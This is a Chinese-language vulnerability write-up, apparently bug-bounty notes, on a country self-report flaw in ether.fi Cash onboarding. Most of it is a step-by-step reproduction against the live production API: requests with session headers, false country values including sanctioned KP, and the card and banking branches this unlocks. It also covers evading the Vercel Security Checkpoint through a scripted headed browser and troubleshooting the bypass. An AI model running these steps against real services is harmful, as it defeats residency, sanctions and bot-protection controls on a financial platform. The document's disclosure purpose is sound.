# ether.fi Cash onboarding 国家门槛自报绕过（业务逻辑 / 合规门槛）

## 结论
`country` 是客户端可写字段，服务端只校验"这个国家是否支持"（返回 isCountrySupported 布尔），
**不校验这个国家是不是用户真所在国**（无 IP 地理、无证件、无地址、无制裁名单校验）。
因此未 KYC 账号可以把 country 写成任意支持国（GB 等），直接改变 onboarding 分支门槛并进入卡/银行流程。

- 影响上限：low。卡发行仍被真实 KYC + 服务端 issuing 凭据挡住，未取得卡号/BIN/额度。
- 同类缺陷的通用判据：**"服务端把用户自报的属性当真，且该属性直接决定后续功能准入"**。

## 前置条件
1. 一个真实生产账号（自助注册即可，普通 retail 用户，userId/accountId 见响应）。
2. 有效 `session_<userId>` Cookie；请求头同时带
   - `X-Active-User: <userId>`
   - `X-Account-Id: <accountId>`
   - `X-Client-Platform: web`
3. 目标前置 Vercel Security Checkpoint：`curl` 直连会被挑战页拦截（429 / 挑战 HTML）。
   需用 headed Chrome（playwright-core）过挑战后，在页面上下文内同源 `fetch()` 发请求。
4. 账号未做 KYC（kycStatus=null），未提交任何证件/地址 —— 这样才能证明门槛是"自报"决定的。

## 复现序列

### 0) 基线：确认身份态与门槛
```
GET https://www.ether.fi/app/cash/api/onboarding/journey
Cookie: session_<userId>=<token>
X-Active-User: <userId>
X-Account-Id: <accountId>
X-Client-Platform: web

200 {"poll":true,"screen":"address","breadcrumb":"sumsub",
     "address":{"residencyBlocked":false,"bankingAvailable":true},
     "access":{"card":{"allowed":false,"source":"legacy_kyc_approved"}}}
```
```
GET /app/cash/api/onboarding/paths?country=<当前未支持国>
→ paths 只有 due，card.supported=false，unsupportedReason="region_not_supported"
```

### 1) 写国 + 回读（这一步才是判据）
```
POST https://www.ether.fi/app/cash/api/v2/users/check-update-country/retail
Content-Type: application/json

{"country":"GB","region":null}

201 {"isCountrySupported":true,"isCountryRegionCashSupported":true}
```
```
GET /app/cash/api/v2/users/me
→ "country":"GB"
```

### 2) 阴性/阳性对照（证明缺的是来源校验，不是白名单校验）
| 写入 country | 响应 | users/me 回读 | journey / paths |
|---|---|---|---|
| US | 201 {"isCountrySupported":false,...} | country=US | paths=["due"]，card.supported=false，residencyBlocked=true |
| KP（制裁国） | 201 同上，**未被拒绝** | country=KP | — |
| GB | 201 {"isCountrySupported":true,...} | country=GB | paths=["rain","due"]，card.supported=true，residencyBlocked=false，bankingAvailable=true |

> 制裁国也被 201 接受并持久化，说明服务端完全没有来源/合规校验。

### 3) 进入被解锁的分支
```
POST /app/cash/api/onboarding/select
{"services":["card"],"entry":"card"}
201 {"kind":"rain","levelName":"rain-consumer-flow-v3"}

POST /app/cash/api/onboarding/select
{"services":["banking"],"entry":"banking"}
201 {"kind":"due","levelName":"Due-consumer-flow-v2"}
```
银行腿会对未 KYC 用户生成 Due 账号，并可读其内联 KYC 数据面：
```
GET /app/cash/api/due/<accountId>/account
200 {"service":"due","approved":false,"kycSubmissionStatus":"init","is_kyc_verified":false}

GET /app/cash/api/due/<accountId>/kyc-requirements
200 {...,"supportsInlineSubmission":true,
     "knownValues":{"address":{"country":"GB"}}}   # 随自报值同步
```

## 上限证据（为什么只算 low）
```
POST /app/cash/api/onboarding/continue-card {}
400 {"code":"no_applicant_to_continue","message":"No existing verification to continue from."}

POST /app/cash/api/onboarding/kyc/consent   400 {"code":"programmatic_kyc_disabled"}
POST /app/cash/api/onboarding/kyc/submit    400 {"code":"programmatic_kyc_disabled"}

GET /app/cash/api/v2/cards/<accountId>      200 {"data":[]}          # 无卡对象
GET /app/cash/api/v1/issuing/cards          401 {"message":"Invalid credentials"}
spending-limits                             只读且与基线零差分
```

## 跨账号边界（同为阴性，别再投）
- `POST /v2/users/check-update-country/retail` body 里带他人 accountId/userId → 只改自身 country（retail 用户级忽略 body accountId）。
- 把 `X-Active-User` 改成无对应 cookie 属主的 uid → 401 `SESSION_INVALID` (1258)。
- `GET /due/<他人 accountId>/account` → 403 Forbidden resource。

## 失败时的常见原因
- 直接 curl → 被 Vercel Security Checkpoint 拦，根本不是应用层响应。必须在 headed 浏览器页面内同源 fetch。
- 只看 POST 的 201 就下结论 → 201 只表示"已记录"，必须 `GET /v2/users/me` 回读 country 才算成立。
- 缺 `X-Active-User` 或与 cookie 属主不一致 → 401 SESSION_INVALID，看起来像漏洞不成立。
- 拿未 KYC 账号去要卡号/BIN → 一定失败（programmatic_kyc_disabled / data:[]），不要把 KYC 拦截误判为"国家绕过没生效"。
